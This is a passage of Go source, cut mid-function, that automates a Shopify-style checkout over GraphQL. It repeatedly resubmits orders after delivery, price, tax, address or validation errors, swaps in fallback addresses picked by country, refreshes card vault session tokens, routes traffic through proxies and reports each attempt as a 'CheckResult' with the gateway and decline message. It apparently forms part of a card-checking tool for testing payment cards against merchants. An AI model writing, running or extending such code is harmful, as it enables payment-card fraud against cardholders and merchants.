							"sessionInput": map[string]interface{}{"sessionToken": sst},
							"queueToken":   queueToken,
							"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
							"delivery": map[string]interface{}{
								"deliveryLines": []interface{}{map[string]interface{}{
									"selectedDeliveryStrategy": map[string]interface{}{
										"deliveryStrategyMatchingConditions": map[string]interface{}{
											"estimatedTimeInTransit": map[string]interface{}{"any": true},
											"shipments":              map[string]interface{}{"any": true},
										},
										"options": map[string]interface{}{},
									},
									"targetMerchandiseLines": map[string]interface{}{"any": true},
									"deliveryMethodTypes":    []string{"NONE"},
									"expectedTotalPrice":     map[string]interface{}{"any": true},
									"destinationChanged":     true,
								}},
								"noDeliveryRequired":            []interface{}{},
								"useProgressiveRates":           false,
								"prefetchShippingRatesStrategy": nil,
								"supportsSplitShipping":         true,
							},
							"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
							"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
							"payment": map[string]interface{}{
								"totalAmount":  map[string]interface{}{"any": true},
								"paymentLines": []interface{}{},
								"billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{
									"address1": "", "city": "", "countryCode": addr.CountryCode,
									"lastName": "", "zoneCode": addr.ZoneCode, "phone": "",
								}},
							},
							"buyerIdentity":         proposalVars["buyerIdentity"],
							"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
							"taxes":                 proposalVars["taxes"],
							"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
							"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
							"nonNegotiableTerms":    nil,
							"scriptFingerprint":     proposalVars["scriptFingerprint"],
							"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
						},
						"operationName": "Proposal",
					}
					_, dTxt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, dBody)
					newQT := queueToken
					var dj map[string]interface{}
					if json.Unmarshal([]byte(dTxt), &dj) == nil {
						if r := navMap(dj, "data", "session", "negotiate", "result"); r != nil {
							if qt := fmt.Sprintf("%v", r["queueToken"]); qt != "" && qt != "<nil>" {
								newQT = qt
							}
						}
					}
					dsv := deepCopyMap(submitVars)
					if inp, ok := dsv["input"].(map[string]interface{}); ok {
						inp["queueToken"] = newQT
						inp["delivery"] = map[string]interface{}{
							"deliveryLines": []interface{}{map[string]interface{}{
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
								"deliveryMethodTypes":    []string{"NONE"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     true,
							}},
							"noDeliveryRequired":            []interface{}{},
							"useProgressiveRates":           false,
							"prefetchShippingRatesStrategy": nil,
							"supportsSplitShipping":         true,
						}
					}
					dsd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": dsv, "operationName": "SubmitForCompletion"}
					_, dst, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, dsd)
					if dst != "" {
						var dj2 map[string]interface{}
						if json.Unmarshal([]byte(dst), &dj2) == nil {
							if sr := navMap(dj2, "data", "submitForCompletion"); sr != nil {
								t2 := fmt.Sprintf("%v", sr["__typename"])
								switch t2 {
								case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
									return evalRetrySubmit(sr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
								case "SubmitFailed":
									return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", sr["reason"])), gateway, totalPrice, currency}
								case "SubmitRejected":
									errs2 := navSlice(sr, "errors")
									if len(errs2) > 0 {
										if em2, ok := errs2[0].(map[string]interface{}); ok {
											c2 := fmt.Sprintf("%v", em2["code"])
											lm2 := fmt.Sprintf("%v", em2["localizedMessage"])
											if c2 != "" && c2 != "<nil>" {
												return CheckResult{false, extractCleanResponse(c2), gateway, totalPrice, currency}
											}
											return CheckResult{false, extractCleanResponse(lm2), gateway, totalPrice, currency}
										}
									}
								}
							}
						}
					}
					return CheckResult{false, "DELIVERY_OPTIONS_CHANGED", gateway, totalPrice, currency}
				}

				fp1Body := map[string]interface{}{
					"id": opIDProposal,
					"variables": map[string]interface{}{
						"sessionInput": map[string]interface{}{"sessionToken": sst},
						"queueToken":   queueToken,
						"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
						"delivery": map[string]interface{}{
							"deliveryLines": []interface{}{map[string]interface{}{
								"destination": map[string]interface{}{
									"partialStreetAddress": map[string]interface{}{
										"address1": addr.Address1, "address2": "", "city": addr.City,
										"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
										"firstName": firstName, "lastName": lastName,
										"zoneCode": addr.ZoneCode, "phone": addr.Phone,
									},
								},
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"any": true},
								"deliveryMethodTypes":    []string{"SHIPPING"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     false,
							}},
							"noDeliveryRequired":            []interface{}{},
							"useProgressiveRates":           false,
							"prefetchShippingRatesStrategy": nil,
							"supportsSplitShipping":         true,
						},
						"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
						"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
						"payment": map[string]interface{}{
							"totalAmount":  map[string]interface{}{"any": true},
							"paymentLines": []interface{}{},
							"billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{
								"address1": "", "city": "", "countryCode": addr.CountryCode,
								"lastName": "", "zoneCode": addr.ZoneCode, "phone": "",
							}},
						},
						"buyerIdentity":         proposalVars["buyerIdentity"],
						"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
						"taxes":                 proposalVars["taxes"],
						"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
						"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
						"nonNegotiableTerms":    nil,
						"scriptFingerprint":     proposalVars["scriptFingerprint"],
						"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
					},
					"operationName": "Proposal",
				}
				_, fp1Txt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fp1Body)
				newStrat := deliveryStrategy
				newShip := shippingAmount
				newTax := taxAmount
				var fp1j map[string]interface{}
				if json.Unmarshal([]byte(fp1Txt), &fp1j) == nil {
					if sp1 := navMap(fp1j, "data", "session", "negotiate", "result", "sellerProposal"); sp1 != nil {
						if dlLines := navSlice(sp1, "delivery", "deliveryLines"); len(dlLines) > 0 {
							if dlm := navMap(dlLines[0]); dlm != nil {
								if avail := navSlice(dlm, "availableDeliveryStrategies"); len(avail) > 0 {
									if stm := navMap(avail[0]); stm != nil {
										if h := fmt.Sprintf("%v", stm["handle"]); h != "" && h != "<nil>" {
											newStrat = h
										}
										if amt := navMap(stm, "amount", "value"); amt != nil {
											newShip = fmt.Sprintf("%v", amt["amount"])
										}
									}
								}
							}
						}
						if taxM := navMap(sp1, "tax", "totalTaxAmount", "value"); taxM != nil {
							newTax = fmt.Sprintf("%v", taxM["amount"])
						}
					}
				}

				if vars1, ok := fp1Body["variables"].(map[string]interface{}); ok {
					if dl1, ok := vars1["delivery"].(map[string]interface{}); ok {
						if dlLines1, ok := dl1["deliveryLines"].([]interface{}); ok && len(dlLines1) > 0 {
							if dlLine1, ok := dlLines1[0].(map[string]interface{}); ok {
								dlLine1["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{},
								}
								dlLine1["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
								dlLine1["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": newShip, "currencyCode": currency}}
								dlLine1["destinationChanged"] = false
							}
						}
					}
					if pay1, ok := vars1["payment"].(map[string]interface{}); ok {
						pay1["billingAddress"] = map[string]interface{}{
							"streetAddress": map[string]interface{}{
								"address1": addr.Address1, "address2": "", "city": addr.City,
								"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
								"firstName": firstName, "lastName": lastName,
								"zoneCode": addr.ZoneCode, "phone": addr.Phone,
							},
						}
					}
				}
				doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fp1Body)

				fsv := deepCopyMap(submitVars)
				if inp, ok := fsv["input"].(map[string]interface{}); ok && inp != nil {
					if fDel, ok := inp["delivery"].(map[string]interface{}); ok {
						if fdLines, ok := fDel["deliveryLines"].([]interface{}); ok && len(fdLines) > 0 {
							if fdl, ok := fdLines[0].(map[string]interface{}); ok {
								fdl["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{"phone": addr.Phone},
								}
								fdl["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": newShip, "currencyCode": currency}}
							}
						}
					}
					if fTax, ok := inp["taxes"].(map[string]interface{}); ok {
						if pt, ok := fTax["proposedTotalAmount"].(map[string]interface{}); ok {
							if v, ok := pt["value"].(map[string]interface{}); ok {
								v["amount"] = newTax
							}
						}
					}
				}
				fsd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": fsv, "operationName": "SubmitForCompletion"}
				_, fst, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, fsd)
				if fst != "" {
					var fsj map[string]interface{}
					if json.Unmarshal([]byte(fst), &fsj) == nil {
						if fsr := navMap(fsj, "data", "submitForCompletion"); fsr != nil {
							ft := fmt.Sprintf("%v", fsr["__typename"])
							switch ft {
							case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
								return evalRetrySubmit(fsr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							case "SubmitFailed":
								return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", fsr["reason"])), gateway, totalPrice, currency}
							case "SubmitRejected":
								ferrs := navSlice(fsr, "errors")
								if len(ferrs) > 0 {
									if fem, ok := ferrs[0].(map[string]interface{}); ok {
										fc := fmt.Sprintf("%v", fem["code"])
										flm := fmt.Sprintf("%v", fem["localizedMessage"])
										if fc != "" && fc != "<nil>" {
											return CheckResult{false, sanitizeMsg(extractCleanResponse(fc)), gateway, totalPrice, currency}
										}
										return CheckResult{false, sanitizeMsg(extractCleanResponse(flm)), gateway, totalPrice, currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{false, "DELIVERY_OPTIONS_CHANGED", gateway, totalPrice, currency}
			}

			isPriceMismatch := code == "MERCHANDISE_EXPECTED_PRICE_MISMATCH" ||
				code == "ORDER_TOTAL_CHANGED" ||
				strings.Contains(combinedLower, "order total has changed")

			if isPriceMismatch {
				newTotal := ""
				if sp := navMap(submitResult, "sellerProposal"); sp != nil {
					for _, k := range []string{"runningTotal", "totalAmount", "total"} {
						if v := navMap(sp, k, "value"); v != nil {
							if a := fmt.Sprintf("%v", v["amount"]); a != "" && a != "<nil>" {
								newTotal = a
								break
							}
						}
					}
				}
				if newTotal == "" {
					if m := regexp.MustCompile(`"(?:runningTotal|totalAmount)"[^}]{0,200}?"amount"\s*:\s*"([0-9]+\.[0-9]+)"`).FindStringSubmatch(submitText); len(m) > 1 {
						newTotal = m[1]
					}
				}
				psvCopy := deepCopyMap(submitVars)
				psd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": psvCopy, "operationName": "SubmitForCompletion"}
				_, pst, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, psd)
				if pst != "" {
					var psj map[string]interface{}
					if json.Unmarshal([]byte(pst), &psj) == nil {
						if psr := navMap(psj, "data", "submitForCompletion"); psr != nil {
							pt2 := fmt.Sprintf("%v", psr["__typename"])
							switch pt2 {
							case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
								if newTotal != "" {
									totalPrice = newTotal
								}
								return evalRetrySubmit(psr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							case "SubmitFailed":
								return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", psr["reason"])), gateway, totalPrice, currency}
							case "SubmitRejected":
								perrs := navSlice(psr, "errors")
								if len(perrs) > 0 {
									if pem, ok := perrs[0].(map[string]interface{}); ok {
										pc := fmt.Sprintf("%v", pem["code"])
										plm := fmt.Sprintf("%v", pem["localizedMessage"])
										if pc != "" && pc != "<nil>" {
											return CheckResult{false, sanitizeMsg(extractCleanResponse(pc)), gateway, totalPrice, currency}
										}
										return CheckResult{false, sanitizeMsg(extractCleanResponse(plm)), gateway, totalPrice, currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency}
			}

			isDeliveryAddr := code == "DELIVERY_ADDRESS" ||
				code == "DELIVERY_ADDRESS_INVALID" ||
				code == "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE" ||
				code == "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE" ||
				strings.Contains(combinedLower, "delivery address") ||
				strings.Contains(combinedLower, "address is invalid") ||
				strings.Contains(combinedLower, "not deliver to this address") ||
				strings.Contains(combinedLower, "ship to this address") ||
				strings.Contains(combinedLower, "no delivery strategy") ||
				strings.Contains(combinedLower, "no delivery available")

			if isDeliveryAddr {
				fbCC := "US"
				if mapped, ok := deliveryFallbackCC[addr.CountryCode]; ok {
					fbCC = mapped
				}
				fbAddr := pickAddrByCountry(fbCC)
				fbShipBody := map[string]interface{}{
					"id": opIDProposal,
					"variables": map[string]interface{}{
						"sessionInput": map[string]interface{}{"sessionToken": sst},
						"queueToken":   queueToken,
						"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
						"delivery": map[string]interface{}{
							"deliveryLines": []interface{}{map[string]interface{}{
								"destination": map[string]interface{}{
									"partialStreetAddress": map[string]interface{}{
										"address1": fbAddr.Address1, "address2": "", "city": fbAddr.City,
										"countryCode": fbAddr.CountryCode, "postalCode": fbAddr.PostalCode,
										"firstName": firstName, "lastName": lastName,
										"zoneCode": fbAddr.ZoneCode, "phone": fbAddr.Phone,
									},
								},
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"any": true},
								"deliveryMethodTypes":    []string{"SHIPPING"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     true,
							}},
							"noDeliveryRequired":            []interface{}{},
							"useProgressiveRates":           false,
							"prefetchShippingRatesStrategy": nil,
							"supportsSplitShipping":         true,
						},
						"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
						"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
						"payment": map[string]interface{}{
							"totalAmount":  map[string]interface{}{"any": true},
							"paymentLines": []interface{}{},
							"billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{
								"address1": "", "city": "", "countryCode": fbAddr.CountryCode,
								"lastName": "", "zoneCode": fbAddr.ZoneCode, "phone": "",
							}},
						},
						"buyerIdentity":         proposalVars["buyerIdentity"],
						"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
						"taxes":                 proposalVars["taxes"],
						"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
						"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
						"nonNegotiableTerms":    nil,
						"scriptFingerprint":     proposalVars["scriptFingerprint"],
						"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
					},
					"operationName": "Proposal",
				}
				_, fbShipTxt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fbShipBody)
				fbStrat := deliveryStrategy
				fbShip := shippingAmount
				fbTax := taxAmount
				var fbj map[string]interface{}
				if json.Unmarshal([]byte(fbShipTxt), &fbj) == nil {
					if sp := navMap(fbj, "data", "session", "negotiate", "result", "sellerProposal"); sp != nil {
						if dlLines := navSlice(sp, "delivery", "deliveryLines"); len(dlLines) > 0 {
							if dlm := navMap(dlLines[0]); dlm != nil {
								if avail := navSlice(dlm, "availableDeliveryStrategies"); len(avail) > 0 {
									if stm := navMap(avail[0]); stm != nil {
										if h := fmt.Sprintf("%v", stm["handle"]); h != "" && h != "<nil>" {
											fbStrat = h
										}
										if amt := navMap(stm, "amount", "value"); amt != nil {
											fbShip = fmt.Sprintf("%v", amt["amount"])
										}
									}
								}
							}
						}
						if taxM := navMap(sp, "tax", "totalTaxAmount", "value"); taxM != nil {
							fbTax = fmt.Sprintf("%v", taxM["amount"])
						}
					}
				}

				fbDelBody := deepCopyMap(fbShipBody)
				if fv, ok := fbDelBody["variables"].(map[string]interface{}); ok {
					if fdel, ok := fv["delivery"].(map[string]interface{}); ok {
						if fdll, ok := fdel["deliveryLines"].([]interface{}); ok && len(fdll) > 0 {
							if fdl, ok := fdll[0].(map[string]interface{}); ok {
								fdl["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": fbStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{},
								}
								fdl["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
								fdl["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": fbShip, "currencyCode": currency}}
								fdl["destinationChanged"] = false
							}
						}
					}
					if fp, ok := fv["payment"].(map[string]interface{}); ok {
						fp["billingAddress"] = map[string]interface{}{
							"streetAddress": map[string]interface{}{
								"address1": fbAddr.Address1, "address2": "", "city": fbAddr.City,
								"countryCode": fbAddr.CountryCode, "postalCode": fbAddr.PostalCode,
								"firstName": firstName, "lastName": lastName,
								"zoneCode": fbAddr.ZoneCode, "phone": fbAddr.Phone,
							},
						}
					}
					if bi, ok := fv["buyerIdentity"].(map[string]interface{}); ok {
						if cust, ok := bi["customer"].(map[string]interface{}); ok {
							cust["countryCode"] = fbAddr.CountryCode
						}
						bi["phoneCountryCode"] = fbAddr.CountryCode
					}
				}
				doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fbDelBody)

				fbsv := deepCopyMap(submitVars)
				if inp, ok := fbsv["input"].(map[string]interface{}); ok {
					if fDel, ok := inp["delivery"].(map[string]interface{}); ok {
						if fdLines, ok := fDel["deliveryLines"].([]interface{}); ok && len(fdLines) > 0 {
							if fdl, ok := fdLines[0].(map[string]interface{}); ok {
								fdl["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": fbStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{"phone": fbAddr.Phone},
								}
								fdl["expectedTotalPrice"] = map[string]interface{}{"any": true}
								if dest, ok := fdl["destination"].(map[string]interface{}); ok {
									if sa, ok := dest["streetAddress"].(map[string]interface{}); ok {
										sa["address1"] = fbAddr.Address1
										sa["city"] = fbAddr.City
										sa["countryCode"] = fbAddr.CountryCode
										sa["postalCode"] = fbAddr.PostalCode
										sa["zoneCode"] = fbAddr.ZoneCode
										sa["phone"] = fbAddr.Phone
									}
								}
							}
						}
					}
					if fPay, ok := inp["payment"].(map[string]interface{}); ok {
						if fPl, ok := fPay["paymentLines"].([]interface{}); ok && len(fPl) > 0 {
							if fPlm, ok := fPl[0].(map[string]interface{}); ok {
								if dpm, ok := fPlm["paymentMethod"].(map[string]interface{}); ok {
									if dcard, ok := dpm["directPaymentMethod"].(map[string]interface{}); ok {
										dcard["billingAddress"] = map[string]interface{}{
											"streetAddress": map[string]interface{}{
												"address1": fbAddr.Address1, "address2": "",
												"city": fbAddr.City, "countryCode": fbAddr.CountryCode,
												"postalCode": fbAddr.PostalCode, "firstName": firstName,
												"lastName": lastName, "zoneCode": fbAddr.ZoneCode, "phone": fbAddr.Phone,
											},
										}
									}
								}
							}
						}
					}
					if fTax, ok := inp["taxes"].(map[string]interface{}); ok {
						if pt, ok := fTax["proposedTotalAmount"].(map[string]interface{}); ok {
							if v, ok := pt["value"].(map[string]interface{}); ok {
								v["amount"] = fbTax
							}
						}
					}
				}
				fbsd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": fbsv, "operationName": "SubmitForCompletion"}
				_, fbst, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, fbsd)
				if fbst != "" {
					var fbj2 map[string]interface{}
					if json.Unmarshal([]byte(fbst), &fbj2) == nil {
						if fbr := navMap(fbj2, "data", "submitForCompletion"); fbr != nil {
							fbt := fmt.Sprintf("%v", fbr["__typename"])
							switch fbt {
							case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
								return evalRetrySubmit(fbr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							case "SubmitFailed":
								return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", fbr["reason"])), gateway, totalPrice, currency}
							case "SubmitRejected":
								fberrs := navSlice(fbr, "errors")
								if len(fberrs) > 0 {
									if fbem, ok := fberrs[0].(map[string]interface{}); ok {
										fbc := fmt.Sprintf("%v", fbem["code"])
										fblm := fmt.Sprintf("%v", fbem["localizedMessage"])
										if fbc != "" && fbc != "<nil>" {
											return CheckResult{false, sanitizeMsg(extractCleanResponse(fbc)), gateway, totalPrice, currency}
										}
										return CheckResult{false, sanitizeMsg(extractCleanResponse(fblm)), gateway, totalPrice, currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{false, "DELIVERY_ADDRESS", gateway, totalPrice, currency}
			}

			isMissingSession := strings.Contains(combinedLower, "missing credit card session") ||
				strings.Contains(combinedLower, "credit card session information")
			if isMissingSession {
				freshTok, freshErr := doVault()
				if freshErr == nil && freshTok != "" {
					rvCopy2 := deepCopyMap(submitVars)
					if inp, ok := rvCopy2["input"].(map[string]interface{}); ok {
						if pay, ok := inp["payment"].(map[string]interface{}); ok {
							if pls, ok := pay["paymentLines"].([]interface{}); ok && len(pls) > 0 {
								if pl, ok := pls[0].(map[string]interface{}); ok {
									if pm, ok := pl["paymentMethod"].(map[string]interface{}); ok {
										if dpm, ok := pm["directPaymentMethod"].(map[string]interface{}); ok {
											dpm["sessionId"] = freshTok
										}
									}
								}
							}
						}
					}
					rv2d := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": rvCopy2, "operationName": "SubmitForCompletion"}
					_, rv2t, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, rv2d)
					if rv2t != "" {
						var rv2j map[string]interface{}
						if json.Unmarshal([]byte(rv2t), &rv2j) == nil {
							rv2sd := navMap(rv2j, "data", "submitForCompletion")
							return evalRetrySubmit(rv2sd, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
						}
					}
				}
			}

			isCustomValidation := code == "VALIDATION_CUSTOM" ||
				code == "PAYMENT_GATEWAY_VALIDATION_ERROR"

			if isCustomValidation {
				freshToken, _ := doVault()
				rvCopy := deepCopyMap(submitVars)
				if freshToken != "" {
					if inp, ok := rvCopy["input"].(map[string]interface{}); ok {
						if pay, ok := inp["payment"].(map[string]interface{}); ok {
							if pls, ok := pay["paymentLines"].([]interface{}); ok && len(pls) > 0 {
								if pl, ok := pls[0].(map[string]interface{}); ok {
									if pm, ok := pl["paymentMethod"].(map[string]interface{}); ok {
										if dpm, ok := pm["directPaymentMethod"].(map[string]interface{}); ok {
											dpm["sessionId"] = freshToken
										}
									}
								}
							}
						}
					}
				}

				rvd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": rvCopy, "operationName": "SubmitForCompletion"}
				_, rvt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, rvd)
				if rvt != "" {
					var rvj map[string]interface{}
					if json.Unmarshal([]byte(rvt), &rvj) == nil {
						if rvr := navMap(rvj, "data", "submitForCompletion"); rvr != nil {
							rvt2 := fmt.Sprintf("%v", rvr["__typename"])
							switch rvt2 {
							case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
								return evalRetrySubmit(rvr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							case "SubmitFailed":
								return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", rvr["reason"])), gateway, totalPrice, currency}
							case "SubmitRejected":
								rverrs := navSlice(rvr, "errors")
								if len(rverrs) > 0 {
									if rvem, ok := rverrs[0].(map[string]interface{}); ok {
										rvc := fmt.Sprintf("%v", rvem["code"])
										rvlm := fmt.Sprintf("%v", rvem["localizedMessage"])
										rvnlm := fmt.Sprintf("%v", rvem["nonLocalizedMessage"])
										if rvc != "" && rvc != "<nil>" && rvc != "VALIDATION_CUSTOM" {
											return CheckResult{false, extractCleanResponse(rvc), gateway, totalPrice, currency}
										}
										if rvlm != "" && rvlm != "<nil>" {
											return CheckResult{false, extractCleanResponse(rvlm), gateway, totalPrice, currency}
										}
										if rvnlm != "" && rvnlm != "<nil>" {
											return CheckResult{false, extractCleanResponse(rvnlm), gateway, totalPrice, currency}
										}
									}
								}
							}
						}
					}
				}
				return CheckResult{false, "VALIDATION_CUSTOM", gateway, totalPrice, currency}
			}

			isTaxNew := code == "TAX_NEW_TAX_MUST_BE_ACCEPTED" ||
				strings.Contains(combinedLower, "new tax") ||
				strings.Contains(combinedLower, "tax must be accepted")

			if isTaxNew {
				newTaxAmt := taxAmount
				if sp := navMap(submitResult, "sellerProposal"); sp != nil {
					for _, k := range []string{"tax", "taxes"} {
						if tv := navMap(sp, k, "totalTaxAmount", "value"); tv != nil {
							if a := fmt.Sprintf("%v", tv["amount"]); a != "" && a != "<nil>" {
								newTaxAmt = a
								break
							}
						}
					}
				}
				if newTaxAmt == taxAmount {
					if m := regexp.MustCompile(`"totalTaxAmount"[^}]{0,200}?"amount"\s*:\s*"([0-9]+\.[0-9]+)"`).FindStringSubmatch(submitText); len(m) > 1 {
						newTaxAmt = m[1]
					}
				}
				txCopy := deepCopyMap(submitVars)
				if inp, ok := txCopy["input"].(map[string]interface{}); ok {
					if taxes, ok := inp["taxes"].(map[string]interface{}); ok {
						if pt, ok := taxes["proposedTotalAmount"].(map[string]interface{}); ok {
							if v, ok := pt["value"].(map[string]interface{}); ok {
								v["amount"] = newTaxAmt
							}
						}
					}
				}
				txd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": txCopy, "operationName": "SubmitForCompletion"}
				_, txt2, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, txd)
				if txt2 != "" {
					var txj map[string]interface{}
					if json.Unmarshal([]byte(txt2), &txj) == nil {
						if txr := navMap(txj, "data", "submitForCompletion"); txr != nil {
							txt3 := fmt.Sprintf("%v", txr["__typename"])
							switch txt3 {
							case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
								return evalRetrySubmit(txr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							case "SubmitFailed":
								return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", txr["reason"])), gateway, totalPrice, currency}
							case "SubmitRejected":
								txerrs := navSlice(txr, "errors")
								if len(txerrs) > 0 {
									if txem, ok := txerrs[0].(map[string]interface{}); ok {
										txc := fmt.Sprintf("%v", txem["code"])
										txlm := fmt.Sprintf("%v", txem["localizedMessage"])
										if txc != "" && txc != "<nil>" {
											return CheckResult{false, sanitizeMsg(extractCleanResponse(txc)), gateway, totalPrice, currency}
										}
										return CheckResult{false, sanitizeMsg(extractCleanResponse(txlm)), gateway, totalPrice, currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{false, "TAX_NEW_TAX_MUST_BE_ACCEPTED", gateway, totalPrice, currency}
			}

			if code == "REQUIRED_ARTIFACTS_UNAVAILABLE" {
				if !requiresShipping && !triedDigital {
					time.Sleep(1 * time.Second)
					raCopy := deepCopyMap(submitVars)
					raData := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": raCopy, "operationName": "SubmitForCompletion"}
					_, raTxt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, raData)
					if raTxt != "" {
						var raJ map[string]interface{}
						if json.Unmarshal([]byte(raTxt), &raJ) == nil {
							if raR := navMap(raJ, "data", "submitForCompletion"); raR != nil {
								raT := fmt.Sprintf("%v", raR["__typename"])
								if raT == "SubmitSuccess" || raT == "SubmitAlreadyAccepted" || raT == "SubmittedForCompletion" || raT == "SubmitSuccessWithReceipt" {
									return evalRetrySubmit(raR, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
								}
							}
						}
					}
					physProd, physErr := fetchProductsPhysical(ourl, proxyStr)
					if physErr == nil && physProd != nil && physProd.VariantID != "" {
